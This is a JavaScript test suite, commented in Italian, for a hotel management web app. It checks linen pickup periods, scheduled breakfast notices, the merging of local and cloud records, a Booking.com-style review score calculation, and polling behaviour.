ok('mercoledi\' e\' vigilia (ritiro giovedi\')', _biaVigiliaGiro(_gg(2026, 8, 26)), true);
ok('venerdi\' e\' vigilia (ritiro sabato)',      _biaVigiliaGiro(_gg(2026, 8, 28)), true);
ok('martedi\' NON e\' vigilia',                  _biaVigiliaGiro(_gg(2026, 8, 25)), false);
ok('sabato NON e\' vigilia',                     _biaVigiliaGiro(_gg(2026, 8, 29)), false);
ok('domenica NON e\' vigilia',                   _biaVigiliaGiro(_gg(2026, 8, 30)), false);
// Il campo "data del giro" la vigilia deve proporre DOMANI: lasciando "oggi" si
// calcolerebbe il periodo sbagliato senza che nulla lo segnali.
ok('domani di lunedi\' 24 e\' martedi\' 25', _biaFmt(_biaDomani(_gg(2026, 8, 24))), '25/08/2026');
ok('domani regge il cambio di mese',         _biaFmt(_biaDomani(_gg(2026, 8, 31))), '01/09/2026');
// La distinta stampata si segna in una chiave sua: l'archivio dei consumi e dei giri
// non va toccato per un promemoria.
ok('la distinta non risulta stampata prima', _biaDistStampata('sa', '25/08/2026'), false);
_biaDist['sa|25/08/2026'] = 1;
ok('una volta segnata, risulta stampata',    _biaDistStampata('sa', '25/08/2026'), true);
ok('e vale solo per quella struttura',       _biaDistStampata('bh', '25/08/2026'), false);
_biaDist = {};

// I giri avvengono anche quando non sono registrati qui: i consumi piu' vecchi del
// calendario sono gia' usciti, e NON devono rientrare nel sacco di domani.
g = _giro(['18/08/2026', '19/08/2026', '21/08/2026'], [], '22/08/2026');
ok('consumi piu\' vecchi: restano fuori', _biaFmt(g.dal), '20/08/2026');
ok('il sabato resta giovedi\' e venerdi\'', _biaPeriodoTxt(g), 'di giovedì 20 e venerdì 21');

// Il calendario vale identico per il Boutique: e' il ritmo del fornitore, non una
// caratteristica della struttura. Ogni struttura ha pero' i SUOI consumi e i SUOI giri.
_bia = { consumi: [{ id: 'x', hotel: 'bh', data: '21/08/2026', q: { Federa: 3 } },
                   { id: 'y', hotel: 'sa', data: '21/08/2026', q: { Federa: 9 } }], giri: [] };
_biaHotel = 'bh';
var gb = _biaPeriodo('bh', '22/08/2026');
ok('Boutique: stesso calendario',      _biaPeriodoTxt(gb), 'di giovedì 20 e venerdì 21');
ok('Boutique: conta i propri consumi', _biaSommaConsumi('bh', gb.dal, gb.al)['Federa'], 3);
ok('SoulArt non entra nel Boutique',   _biaSommaConsumi('bh', gb.dal, gb.al)['Federa'] !== 12, true);

// Il calendario NON deve mai scavalcare un giro registrato: un giro saltato resta
// assorbito dal successivo, che copre il buco da solo.
g = _giro(['23/08/2026'], ['22/08/2026'], '27/08/2026');   // giovedi', ultimo giro sabato
ok('giro saltato: copre il buco',   _biaFmt(g.dal), '22/08/2026');
ok('il giro registrato ha la meglio', g.fonte, 'giro');

sez('Biancheria: la casella Ricevuto');
// Il difetto: la casella chiamava biaRender() a ogni tasto, che ridisegnava la tabella
// con il valore calcolato — la cifra digitata spariva e sembrava impossibile inserirla.
ok('Ricevuto aggiorna solo il delta',      /oninput="biaAggiornaDelta\(\)"/.test(String(biaRender)), true);
ok('Ricevuto non ridisegna il pannello',   /id="bia-r-\$\{i\}"[^>]*oninput="biaRender/.test(String(biaRender)), false);
ok('la cella del delta e\' identificabile', /id="bia-d-\$\{i\}"/.test(String(biaRender)), true);
// L'avviso diceva "mancano" anche quando rientrava piu' roba di quanta ne era uscita.
ok('meno pezzi: mancano',   /mancano 4 pezzi/.test(_biaMsgDiff(-4)), true);
ok('piu\' pezzi: non "mancano"', /mancano/.test(_biaMsgDiff(3)), false);
ok('in pari: nessun avviso',  _biaMsgDiff(0), '');

sez('Anno del turno');
var oggi = new Date(); var A = oggi.getFullYear();
function annoDi(iso) { var d = _annoPlausibile(new Date(iso + 'T12:00:00')); return d.getFullYear(); }
var mm = String(oggi.getMonth() + 1).padStart(2, '0'), gg = String(oggi.getDate()).padStart(2, '0');
ok('anno sbagliato di uno: corretto', annoDi((A - 1) + '-' + mm + '-' + gg), A);
ok('data odierna: non toccata',       annoDi(A + '-' + mm + '-' + gg), A);

sez('Nomi del turno');
function soloCognome(n) { return _nomeIniz(n).replace(/<span class="s-ini">[\s\S]*?<\/span>/g, ''); }
ok('su smartphone resta il cognome', soloCognome('Maddaloni M.'), 'Maddaloni');
ok('cognome composto',               soloCognome('De Rosa T.'),   'De Rosa');
ok('nome senza iniziale intatto',    soloCognome('Extra Night'),  'Extra Night');

sez('Avvisi Breakfast programmati');
// Avviso attuale con Inizio/Fine e avvisi programmati "dal … al …". Dal 30/11/2026 OGNI
// avviso valido oggi va a schermo, uno sotto l'altro (prima l'attuale, poi i programmati).
(function(){
  var b = { enabled: true, message: 'Vecchio', al: '2026-10-10',
            programmati: [{ message: 'Nuovo', dal: '2026-10-11', al: '2026-10-20' }] };
  ok('prima del via: l\'attuale',                 _bkfAvvisoDiOggi(b, '2026-10-05'), 'Vecchio');
  ok('l\'ultimo giorno dell\'attuale: ancora lui', _bkfAvvisoDiOggi(b, '2026-10-10'), 'Vecchio');
  ok('dal primo giorno: il programmato',          _bkfAvvisoDiOggi(b, '2026-10-11'), 'Nuovo');
  ok('l\'ultimo giorno del programmato',          _bkfAvvisoDiOggi(b, '2026-10-20'), 'Nuovo');
  ok('dopo: niente',                              _bkfAvvisoDiOggi(b, '2026-10-21'), '');
  ok('spento: niente, anche col testo',           _bkfAvvisoDiOggi({ enabled: false, message: 'X' }, '2026-10-05'), '');
  ok('senza "fino al": resta acceso',             _bkfAvvisoDiOggi({ enabled: true, message: 'X' }, '2030-01-01'), 'X');
  ok('il programmato parte anche a interruttore spento',
     _bkfAvvisoDiOggi({ enabled: false, message: '', programmati: [{ message: 'P', dal: '2026-10-01', al: '' }] }, '2026-10-05'), 'P');
  ok('programmato senza giorno d\'inizio: non parte',
     _bkfAvvisoDiOggi({ enabled: false, message: '', programmati: [{ message: 'P', dal: '', al: '' }] }, '2026-10-05'), '');
  ok('i vecchi avvisi senza date si leggono come prima',
     JSON.stringify(_bkfBannerNorm({ day: { enabled: true, message: 'A' } }).day), '{"enabled":true,"message":"A","programmati":[]}');
  ok('salvataggio: manca il giorno d\'inizio',
     /manca la data di inizio/.test(_bkfBannerErrore({ day: { programmati: [{ message: 'P', dal: '', al: '' }] } }, '2026-10-05')), true);
  ok('salvataggio: finisce prima di cominciare',
     /prima di cominciare/.test(_bkfBannerErrore({ day: { programmati: [{ message: 'P', dal: '2026-10-09', al: '2026-10-08' }] } }, '2026-10-05')), true);
  ok('salvataggio: attuale che finisce prima di cominciare',
     /attuale finisce prima/.test(_bkfBannerErrore({ day: { enabled: true, message: 'A', dal: '2026-10-09', al: '2026-10-08' } }, '2026-10-05')), true);
  ok('attuale con data di inizio: prima non si vede',  _bkfAvvisoDiOggi({ enabled: true, message: 'A', dal: '2026-10-09' }, '2026-10-08'), '');
  ok('attuale con data di inizio: dal giorno sì',      _bkfAvvisoDiOggi({ enabled: true, message: 'A', dal: '2026-10-09' }, '2026-10-09'), 'A');
  ok('salvataggio: date giuste, nessun errore',
     _bkfBannerErrore({ day: { programmati: [{ message: 'P', dal: '2026-10-09', al: '2026-10-12' }] } }, '2026-10-05'), '');
})();

sez('Avvisi Breakfast: il cloud non cancella quello appena scritto');
// 30/11/2026 (QM: «ho inserito il terzo avviso ma non lo salva»): la sincronizzazione
// ridisegna il pannello e lo ricaricava dal cloud, che dopo un salvataggio puo' ridare
// per un minuto la versione vecchia. Con modifiche in corso o appena salvate non si ricarica.
(function () {
  var _f = fetch, n = 0, _m = _bkfBannerModificato, _s = _bkfBannerSalvatoAlle;
  fetch = function () { n++; return Promise.resolve({ json: function () { return Promise.resolve({ value: null }); } }); };
  _bkfBannerModificato = false; _bkfBannerSalvatoAlle = 0;
  ok('niente in corso: si rilegge il cloud',          _bkfBannerTieniLocale(Date.now()), false);
  _bkfBannerModificato = true;
  ok('modifiche non salvate: resta quella a schermo', _bkfBannerTieniLocale(Date.now()), true);
  n = 0; miniappLoadBkfBanner();
  ok('modifiche non salvate: il cloud non si legge',  n, 0);
  _bkfBannerModificato = false; _bkfBannerSalvatoAlle = Date.now() - 30000;
  ok('salvato da 30 secondi: resta quello salvato',   _bkfBannerTieniLocale(Date.now()), true);
  _bkfBannerSalvatoAlle = Date.now() - 5 * 60000;
  ok('salvato da 5 minuti: si rilegge il cloud',      _bkfBannerTieniLocale(Date.now()), false);
  n = 0; miniappLoadBkfBanner();
  ok('e infatti lo rilegge',                          n, 1);
  ok('salvare azzera le modifiche in sospeso',        /_bkfBannerModificato=false;_bkfBannerSalvatoAlle=Date\.now\(\)/.test(String(miniappSaveBkfBannerToKV)), true);
  ok('aggiungere un programmato e\' una modifica',     /_bkfBannerModificato=true/.test(String(miniappApriProgBkfBanner)), true);
  fetch = _f; _bkfBannerModificato = _m; _bkfBannerSalvatoAlle = _s;
})();

sez('Avvisi Breakfast: piu\' di un programmato');
// Dal 30/11/2026 (richiesta del QM) i programmati sono un elenco, e un programmato non
// prende MAI il posto dell'attuale: lo sostituiva, e il QM perdeva un avviso ancora valido.
(function(){
  var b = { enabled: true, message: 'Attuale', al: '2026-11-30', programmati: [
    { message: 'Terzo',   dal: '2026-12-20', al: '2026-12-24' },
    { message: 'Primo',   dal: '2026-12-01', al: '2026-12-05' },
    { message: 'Secondo', dal: '2026-12-10', al: '2026-12-15' } ] };
  ok('tre programmati: prima di tutti l\'attuale',  _bkfAvvisoDiOggi(b, '2026-11-30'), 'Attuale');
  ok('tre programmati: il primo nei suoi giorni',   _bkfAvvisoDiOggi(b, '2026-12-03'), 'Primo');
  ok('tre programmati: fra due, niente',            _bkfAvvisoDiOggi(b, '2026-12-07'), '');
  ok('tre programmati: il secondo',                 _bkfAvvisoDiOggi(b, '2026-12-12'), 'Secondo');
  ok('tre programmati: il terzo',                   _bkfAvvisoDiOggi(b, '2026-12-24'), 'Terzo');
  ok('stessi giorni: tutti e due, in ordine di inizio',
     _bkfAvvisoDiOggi({ enabled: false, message: '', programmati: [
       { message: 'B', dal: '2026-12-02', al: '' }, { message: 'A', dal: '2026-12-01', al: '' } ] }, '2026-12-03'), 'A\n\nB');
  ok('il vecchio "prossimo" si legge ancora sul telefono',
     _bkfAvvisoDiOggi({ enabled: false, message: '', prossimo: { message: 'P', dal: '2026-10-01', al: '' } }, '2026-10-05'), 'P');
  var n = _bkfBannerNorm({ day: JSON.parse(JSON.stringify(b)) });
  ok('si salvano tutti e tre, in ordine di inizio',
     n.day.programmati.map(function(p){ return p.message; }).join(','), 'Primo,Secondo,Terzo');
  ok('il vecchio "prossimo" diventa un elenco di uno',
     _bkfBannerNorm({ day: { prossimo: { message: 'P', dal: '2026-10-01', al: '' } } }).day.programmati.length, 1);
  // Il caso vero del 30/11/2026: gruppo A attuale fino all'8, gruppo B programmato da OGGI,
  // gruppo C a meta' mese. Salvando, A spariva (B ne prendeva il posto).
  var q = _bkfBannerNorm({ day: { enabled: true, message: 'Gruppo A', dal: '2026-11-30', al: '2026-12-08', programmati: [
    { message: 'Gruppo C', dal: '2026-12-09', al: '2026-12-13' }, { message: 'Gruppo B', dal: '2026-11-30', al: '2026-12-07' } ] } });
  _bkfBannerPulisci(q, '2026-11-30');
  ok('gruppo B da oggi: l\'attuale resta il gruppo A', q.day.message, 'Gruppo A');
  ok('gruppo B da oggi: B e C restano programmati',  q.day.programmati.map(function(p){ return p.message; }).join(','), 'Gruppo B,Gruppo C');
  ok('oggi sul telefono: A e B, uno sotto l\'altro',  _bkfAvvisoDiOggi(q.day, '2026-11-30'), 'Gruppo A\n\nGruppo B');
  ok('l\'8: solo A (B e\' finito il 7)',             _bkfAvvisoDiOggi(q.day, '2026-12-08'), 'Gruppo A');
  ok('il 10: solo C',                               _bkfAvvisoDiOggi(q.day, '2026-12-10'), 'Gruppo C');
  ok('la riga «Oggi» li dice tutti e due',          /attuale.*\+ il programmato del 30\/11/.test(_bkfBannerStato(q.day, '2026-11-30')), true);
  // Quelli finiti mentre nessuno guardava si tolgono.
  var vecchi = _bkfBannerNorm({ day: { enabled: false, message: '', programmati: [
    { message: 'Finito', dal: '2026-11-01', al: '2026-11-05' }, { message: 'Futuro', dal: '2026-12-20', al: '' } ] } });
  _bkfBannerPulisci(vecchi, '2026-11-30');
  ok('finiti tolti, futuri tenuti',               vecchi.day.programmati.map(function(p){ return p.message; }).join(','), 'Futuro');
  ok('errore sul secondo programmato: dice quale',
     /programmato 2 finisce prima/.test(_bkfBannerErrore({ day: { programmati: [
       { message: 'A', dal: '2026-12-01', al: '' }, { message: 'B', dal: '2026-12-09', al: '2026-12-08' } ] } }, '2026-11-30')), true);
  ok('una riga lasciata vuota non e\' un errore',
     _bkfBannerErrore({ day: { programmati: [{ message: '', dal: '', al: '' }] } }, '2026-11-30'), '');
  ok('sul cloud le righe vuote non vanno',
     _bkfBannerPerCloud({ day: { enabled: false, message: '', programmati: [{ message: '', dal: '', al: '' }, { message: 'A', dal: '2026-12-01', al: '' }] } }).day.programmati.length, 1);
})();

sez('Finestre di avviso');
// I vecchi messaggi contenevano a capo scritti con \n, che in HTML non mandano a capo:
// cqAvviso deve dividerli in titolo + spiegazione e convertire gli a capo.
var _vistoAvviso = null;
var _cqApriVero = _cqApri;
_cqApri = function (o) { _vistoAvviso = o; return Promise.resolve(true); };
cqAvviso('Inserisci la data.');
ok('messaggio breve: tutto nel titolo', _vistoAvviso.titolo, 'Inserisci la data.');
ok('messaggio breve: nessuna spiegazione', _vistoAvviso.testo, '');
cqAvviso('Prima riga.\nSeconda riga.\nTerza riga.');
ok('messaggio lungo: titolo = prima riga', _vistoAvviso.titolo, 'Prima riga.');
ok('messaggio lungo: a capo convertiti', _vistoAvviso.testo, 'Seconda riga.<br>Terza riga.');
ok('nessun a capo grezzo nel titolo', /\n/.test(_vistoAvviso.titolo), false);
_cqApri = _cqApriVero;

// ─────────────────────────────────────────────────────────────────────────────
sez('Pulizia dei dati di una funzione dismessa');
// Cancella le chiavi nel browser e, solo in produzione e una volta sola, nel cloud. Dalla
// copia di sviluppo il cloud di produzione non si tocca.
(function () {
  localStorage.setItem('qm_prestay', '{"x":1}');
  localStorage.setItem('qm_prestay_mailcfg', '{}');
  localStorage.removeItem('qm_dismessi_ok');
  _qmPulisciDismessi();
  ok('dismessi: tolti dal browser', localStorage.getItem('qm_prestay'), null);
  ok('dismessi: anche le impostazioni', localStorage.getItem('qm_prestay_mailcfg'), null);
  ok('dismessi: in produzione si cancellano le tre chiavi del cloud', _qmDismessiDaCancellare().length, 3);
  location.hostname = 'localhost';
  ok('dismessi: la copia di sviluppo non tocca il cloud', _qmDismessiDaCancellare().length, 0);
  location.hostname = 'compass-qm.com';
  localStorage.setItem('qm_dismessi_ok', '1');
  ok('dismessi: una volta fatta non si ripete', _qmDismessiDaCancellare().length, 0);
  localStorage.removeItem('qm_dismessi_ok');
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Archivi a elenchi: DVR, Biancheria, Resi non si sovrascrivono');
// Stessa forma per tutti e tre: un oggetto le cui proprieta' sono elenchi di record con
// `id`. Prima si scriveva l'oggetto intero, quindi una copia vecchia poteva cancellare
// quello che era stato aggiunto da un'altra postazione.

// Resi biancheria: due righe registrate su postazioni diverse.
var A1 = _qmFondiElenchi(
  { righe: [{ id: 'r1', qta: 3 }], ritiri: [], tipologie: ['Federa', 'Telo doccia'] },
  { righe: [{ id: 'r2', qta: 5 }], ritiri: [], tipologie: null },
  new Set());
ok('resi: nessuna riga persa',        A1.righe.length, 2);
ok('resi: ordine e identita',         A1.righe.map(function (r) { return r.id; }).join(','), 'r1,r2');
// `tipologie` e' un elenco di stringhe: e' un'impostazione, non un registro, e non va
// unita record per record — altrimenti si duplicherebbe a ogni salvataggio.
ok('resi: tipologie non duplicate',   A1.tipologie.length, 2);
ok('elenco di stringhe non e un registro', _qmElencoRecord(['Federa']), false);
ok('elenco vuoto vale come registro',      _qmElencoRecord([]), true);

// A parita' di id vince la copia locale: e' quella appena modificata a mano.
var A2 = _qmFondiElenchi(
  { righe: [{ id: 'r1', qta: 3 }] },
  { righe: [{ id: 'r1', qta: 9 }] }, new Set());
ok('stesso id: vince la modifica locale', A2.righe[0].qta, 9);

// Un record eliminato di proposito non torna dentro alla prima fusione.
var A3 = _qmFondiElenchi(
  { righe: [{ id: 'r1' }, { id: 'r2' }] },
  { righe: [{ id: 'r2' }] }, new Set(['r1']));
ok('record eliminato non torna',      A3.righe.map(function (r) { return r.id; }).join(','), 'r2');

// DVR: annidato per societa', quindi la fusione deve scendere di un livello.
var D = _qmFondiElenchi(
  { geriart: { dipendenti: [{ id: 'd1', nome: 'Rossi Mario' }], visite: [] } },
  { geriart: { dipendenti: [{ id: 'd2', nome: 'Neri Ada' }], visite: [] } },
  new Set());
ok('dvr: fusione annidata per societa', D.geriart.dipendenti.length, 2);

// Biancheria: una registrazione che sta solo sul cloud non deve sparire.
var B = _qmFondiElenchi(
  { consumi: [{ id: 'c1', data: '21/08/2026' }], giri: [{ id: 'g1' }] },
  { consumi: [], giri: [] }, new Set());
ok('biancheria: consumo solo sul cloud conservato', B.consumi.length, 1);
ok('biancheria: giro solo sul cloud conservato',    B.giri.length, 1);

// Copia locale completamente vuota: e' il caso che ha fatto il danno il 22/08/2026.
var V2 = _qmFondiElenchi({ righe: [{ id: 'r1' }, { id: 'r2' }] }, {}, new Set());
ok('copia vuota non cancella l archivio', V2.righe.length, 2);

// ─────────────────────────────────────────────────────────────────────────────
sez('Punteggio Booking: fasce annuali, come Booking (04/10/2026)');
// Fino al 04/10/2026 Compass usava un'emivita calibrata per struttura: sulle 34 letture
// vere ne riproduceva 13, e sull'ultima sbagliava la cifra a SoulArt, Principe e Art
// Resort. Booking fa la MEDIA di ogni anno e pesa le tre medie (studio 2025: 85/10/5;
// sui nostri dati 90/6/4). Qui solo voti inventati.
var GG = 86400000;
var OGGI = new Date('2026-10-04T12:00:00').getTime();
function _r(giorniFa, voto) { return { _dateTs: OGGI - giorniFa * GG, _score: voto }; }
var A = [_r(10, 10), _r(100, 10), _r(200, 10)];                 // ultimo anno: tutti 10
var B = []; for (var i = 0; i < 50; i++) B.push(_r(400 + i, 6)); // secondo anno: 50 da 6
var C3 = [_r(800, 2)];                                           // terzo anno: un 2
// La meccanica si prova coi pesi di prima del cambio di ottobre 2026 (numeri tondi).
var PV = [0.9, 0.06, 0.04];
var PB = punteggioBooking(A.concat(B, C3), PV, OGGI);
ok('pesi fino a ottobre 2026: 90/6/4', revPesiAl(new Date('2026-09-15T12:00:00')).join('/'), '0.9/0.06/0.04');
ok('media per anno pesata: 0.9*10 + 0.06*6 + 0.04*2', Math.round(PB.score * 1000) / 1000, 9.44);
ok('50 recensioni del secondo anno non pesano piu\' di 3 dell\'ultimo', PB.anni[0].quota > PB.anni[1].quota * 10, true);
ok('un anno vuoto non conta: il suo peso va agli altri',
   Math.round(punteggioBooking(A.concat(C3), PV, OGGI).score * 1000) / 1000,
   Math.round((0.9 * 10 + 0.04 * 2) / 0.94 * 1000) / 1000);
ok('a 36 mesi esce', punteggioBooking([_r(1095, 1), _r(5, 9)], PV, OGGI).score, 9);
ok('a 364 giorni e\' ancora ultimo anno, a 365 no', _revAnno(364.9) + '/' + _revAnno(365), '0/1');
// La nuova recensione sposta la media dell'ULTIMO anno: calcolo esatto, non approssimato.
var dopo = punteggioBooking(A.concat(B, C3, [_r(0, 5)]), PV, OGGI).score;
ok('impatto di un 5 calcolato esatto', Math.round(revConNuove(PB, 5) * 1e6), Math.round(dopo * 1e6));
ok('peso di una recensione: quota dell\'anno divisa per quante sono', Math.round(revPesoDi(PB, 420) * 1e6), Math.round(PB.anni[1].quota / 50 * 1e6));
// Booking arrotonda (8.85 -> 8.9), senza farsi ingannare dalla virgola mobile.
ok('8.85 si mostra 8.9', revDisplay(8.85), 8.9);
ok('8.8499 si mostra 8.8', revDisplay(8.8499), 8.8);
ok('soglia per vedere 8.9', Math.round(revSoglia(8.9) * 100) / 100, 8.85);
// Nessun parametro per struttura: un parametro libero spiega qualunque lettura e non
// prevede niente (e' quello che e' successo con l'emivita).
ok('niente emivita', typeof revHl === 'undefined' && typeof REV_HL_DEFAULT === 'undefined', true);
ok('niente calibrazione a emivita', typeof calibraHalfLife === 'undefined' && typeof calibraDaOsservazioni === 'undefined', true);
ok('l\'ultimo punto dell\'andamento non guarda nel futuro', /Math\.min\(refDate\.getTime\(\)\+30\*24\*60\*60\*1000,Date\.now\(\)\)/.test(String(openScoreTrend)), true);
ok('andamento score con due decimali', /pt\.v\.toFixed\(2\)/.test(String(openScoreTrend)) && !/pt\.v\.toFixed\(1\)/.test(String(openScoreTrend)), true);
ok('grafico e scadenze usano la stessa formula della card',
   /punteggioBooking\(scored,revPesiAl\(refTs\),refTs\)/.test(String(openScoreTrend)) && /REV_PESI_ANNI/.test(String(revRenderExpiring)), true);
// Previsioni
var SIM = A.concat(B);
ok('obiettivo raggiungibile con dei 10', revSimulaTarget(SIM, REV_PESI_ANNI, 9.9, 10, 3 / 365, OGGI).raggiungibile, true);
ok('con voti sotto la soglia non si arriva mai', revSimulaTarget(SIM, REV_PESI_ANNI, 9.9, 9, 3 / 365, OGGI).motivo, 'flusso');
// La leva vera: le recensioni che compiono un anno passano alla fascia del secondo anno.
var EF = revEffettoScadenze([_r(300, 10), _r(30, 6), _r(400, 6)], PV, OGGI, 90);
ok('si vede chi compie un anno nei prossimi 90 giorni', EF.nCambio, 1);
ok('e il punteggio scende da solo se era un 10', EF.deriva < 0, true);

// ─────────────────────────────────────────────────────────────────────────────

// ─────────────────────────────────────────────────────────────────────────────
sez('Punteggio Booking: il cambio di pesi di ottobre 2026 (26/11/2026)');
// Dal 09/10/2026 la formula 90/6/4 sbagliava 8 letture vere su 9, sempre in eccesso: fra il
// 03/10 e il 09/10 Booking ha cambiato i pesi. Sulle letture di dopo: 70/30/0 (il terzo
// anno non conta, una recensione esce a 24 mesi). Le letture di PRIMA restano verificate
// coi pesi di allora: con un solo peso per tutto il passato il pannello Verifica le
// segnerebbe sbagliate. Qui solo voti inventati.
ok('pesi di oggi 70/30/0', REV_PESI_ANNI.join('/'), '0.7/0.3/0');
ok('dal 06/10/2026 i pesi nuovi', revPesiAl(new Date('2026-10-06T00:00:00')).join('/'), '0.7/0.3/0');
ok('il 05/10/2026 ancora i vecchi', revPesiAl(new Date('2026-10-05T23:59:00')).join('/'), '0.9/0.06/0.04');
ok('senza data: i pesi di oggi', revPesiAl().join('/'), REV_PESI_ANNI.join('/'));
// Stesso insieme, due momenti: ultimo anno tutto 10, secondo anno tutto 6.
var T1 = new Date('2026-09-01T12:00:00').getTime(), T2 = new Date('2026-11-20T12:00:00').getTime();
function _rt(ts, gg, v) { return { _dateTs: ts - gg * GG, _score: v }; }
var REC1 = [_rt(T1, 10, 10), _rt(T1, 100, 10), _rt(T1, 500, 7), _rt(T1, 600, 7)];
// a T1: (0.9*10 + 0.06*7) / 0.96 (terzo anno vuoto, peso ridistribuito) = 9.81 → 9.8
// a T2 (80 giorni dopo, nessuna nuova): 0.7*10 + 0.3*7 = 9.1 (coi vecchi pesi sarebbe 9.8)
var VER = revVerifica(REC1, [{ ts: new Date(T1).toISOString(), display: 9.8 }, { ts: new Date(T2).toISOString(), display: 9.1 }], T2);
ok('lettura di settembre verificata coi pesi di settembre', VER.righe.find(function (r) { return r.ts === new Date(T1).toISOString(); }).ok, true);
ok('lettura di novembre verificata coi pesi nuovi', VER.righe.find(function (r) { return r.ts === new Date(T2).toISOString(); }).ok, true);
ok('tutte e due giuste', VER.nOk + '/' + VER.nTot, '2/2');
// Il terzo anno non conta più: una recensione di 30 mesi non sposta niente.
var OG = new Date('2026-11-20T12:00:00').getTime();
ok('un 1 di 30 mesi fa non conta più',
   punteggioBooking([_rt(OG, 5, 9), _rt(OG, 900, 1)], REV_PESI_ANNI, OG).score, 9);
ok('con i vecchi pesi contava', punteggioBooking([_rt(OG, 5, 9), _rt(OG, 900, 1)], PV, OG).score < 9, true);
// Le "scadenze" sono a 24 mesi: lì una recensione smette di contare.
ok('finestra utile oggi: 24 mesi', revFinestraUtile(REV_PESI_ANNI), 730);
ok('finestra utile coi vecchi pesi: 36 mesi', revFinestraUtile(PV), 1095);
var EF2 = revEffettoScadenze([_rt(OG, 30, 9), _rt(OG, 700, 2), _rt(OG, 1000, 2)], REV_PESI_ANNI, OG, 90);
ok('esce chi compie 24 mesi, non chi ne ha già 33', EF2.nUscita, 1);
ok('e il punteggio sale se era un 2', EF2.deriva > 0, true);
ok('il pannello scadenze guarda la finestra utile', /revFinestraUtile\(REV_PESI_ANNI\)/.test(String(revRenderExpiring)), true);
ok('la verifica usa i pesi di quel momento', /revPesiAl\(t\)/.test(String(revVerifica)), true);

sez('Polling: si ferma a scheda nascosta, riparte quando torna');
// Un cancello rotto qui non si vede: se il giro non ripartisse piu', la postazione
// resterebbe ferma senza dire niente — ed e' proprio da una copia ferma che sono partite
// le sovrascritture del 22/08/2026. Vale la pena controllarlo.
var _pGiri = 0;
var _pFn = function () { _pGiri++; return Promise.resolve(); };
// `ms` piccolo: la guardia anti-raffica vale ms/3, qui trascurabile.
var _pTick = _qmPolling(_pFn, 3);

document.visibilityState = 'hidden';
_pTick();
ok('scheda nascosta: nessuna lettura',        _pGiri, 0);

document.visibilityState = 'visible';
_pTick();
ok('tornata visibile: il giro riparte',       _pGiri, 1);

// Alternare due finestre a raffica non deve moltiplicare le letture.
_pTick();
ok('seconda chiamata immediata: nessun giro', _pGiri, 1);

document.visibilityState = 'hidden';
_pTick();
ok('di nuovo nascosta: resta ferma',          _pGiri, 1);
document.visibilityState = 'visible';

// ── La finestra dimenticata aperta si addormenta da sola ───────────────────
// Il cancello a scheda nascosta non basta: una finestra lasciata IN PRIMO PIANO con nessuno
// davanti legge il cloud ogni minuto tutto il giorno. Capita spesso, a casa e in albergo, e
// chi l'ha lasciata aperta quasi mai e' li' per chiuderla.
var _pTocco = _qmUltimoTocco;
// Ogni prova parte da un contatore nuovo: la guardia anti-raffica di `_qmPolling` blocca i
// giri troppo ravvicinati, e qui i controlli girano tutti dentro lo stesso millisecondo.
function _pFresco() { _pGiri = 0; return _qmPolling(_pFn, 3); }

_qmUltimoTocco = Date.now() - QM_INATTIVO_MS - 1000;   // nessun segno di vita da mezz'ora
_pFresco()();
ok('aperta ma abbandonata: il giro si ferma', _pGiri, 0);
// Non in silenzio: una copia visibile e vecchia e' il punto di partenza di ogni
// sovrascrittura, quindi chi passa davanti deve sapere che quei numeri sono fermi.
ok('e lo dichiara a schermo',                 _qmInPausa, true);
ok('con un testo che dice come riprendere',   /tocca lo schermo/.test(_qmTestoPausa()), true);
ok('e che i dati sono fermi',                 /non si stanno aggiornando/.test(_qmTestoPausa()), true);

_qmUltimoTocco = Date.now();                            // qualcuno torna e tocca
_pFresco()();
ok('al primo tocco riparte',                  _pGiri, 1);
ok('e l\'avviso di pausa sparisce',            _qmInPausa, false);

// Mezz'ora e' la soglia: un minuto prima si continua a lavorare normalmente.
_qmUltimoTocco = Date.now() - QM_INATTIVO_MS + 60000;
_pFresco()();
ok('poco sotto la soglia non si mette in pausa', _pGiri, 1);
_qmUltimoTocco = _pTocco;

// 27/09/2026: una sola lettura rimasta appesa (Mac tornato dallo stop) teneva il giro "in
// corso" per sempre: quella postazione non riceveva piu' arrivi, registration card e Piano,
// e lo Stato del sistema restava verde. Riprodotto nel browser prima di correggere.
(function(){
  var giri = 0;
  var tick = _qmPolling(function () { giri++; return new Promise(function () {}); }, 3);  // non finisce mai
  tick();
  ok('giro appeso: parte una volta', giri, 1);
  tick();
  ok('subito dopo si aspetta ancora', giri, 1);
  var t = Date.now(); while (Date.now() - t < 10) {}                 // piu' di due intervalli
  tick();
  ok('fermo da troppo: il giro riparte lo stesso', giri, 2);
})();
ok('le letture dal cloud hanno un tempo massimo', _qmLetturaBreve(PROXY + '/kv/get?key=qm_piano'), true);
ok('anche il controllo del Worker',              _qmLetturaBreve(PROXY + '/versione'), true);
ok('le scritture no (ritentano da sole)',        _qmLetturaBreve(PROXY + '/kv/set'), false);
ok('le chiamate all\'AI no (durano a lungo)',    _qmLetturaBreve(PROXY + '/v1/messages'), false);
ok('il tempo massimo sta sotto un giro',         QM_LETTURA_MAX_MS < 60000 && QM_LETTURA_MAX_MS >= 10000, true);

// ─────────────────────────────────────────────────────────────────────────────
sez('Resi biancheria: il taglio del periodo alla consegna');
// Raimondo passa alle 8:00, prima che le cameriere lavorino: i resi trovati nella
// giornata STESSA del ritiro non sono nel sacco che porta via. Prima si chiudevano tutte
// le righe aperte, quelle di oggi comprese, e quei pezzi sparivano dentro una distinta
// gia' consegnata — un ammanco che poi nessuno sa spiegare, e che sulla carta non si vede.
_resi = {
  righe: [
    { id: 'x1', hotel: 'sa', data: '28/08/2026', tipologia: 'Federa',       qta: 4, ritiroId: null },
    { id: 'x2', hotel: 'sa', data: '31/08/2026', tipologia: 'Telo doccia',  qta: 2, ritiroId: null },
    // il giorno stesso del ritiro: resta aperto, va nel sacco successivo
    { id: 'x3', hotel: 'sa', data: '01/09/2026', tipologia: 'Federa',       qta: 3, ritiroId: null },
    // gia' consegnato in un ritiro precedente: non deve rientrare
    { id: 'x4', hotel: 'sa', data: '20/08/2026', tipologia: 'Accappatoio',  qta: 1, ritiroId: 'vecchio' },
    // l'altra struttura: i due sacchi sono distinti e si consegnano separatamente
    { id: 'x5', hotel: 'bh', data: '28/08/2026', tipologia: 'Federa',       qta: 9, ritiroId: null }
  ],
  ritiri: [], tipologie: null
};
_resiHotel = 'sa';

var RC = _resiDaConsegnare('01/09/2026');
ok('consegna solo i giorni PRIMA del ritiro', RC.map(function (r) { return r.id; }).join(','), 'x1,x2');
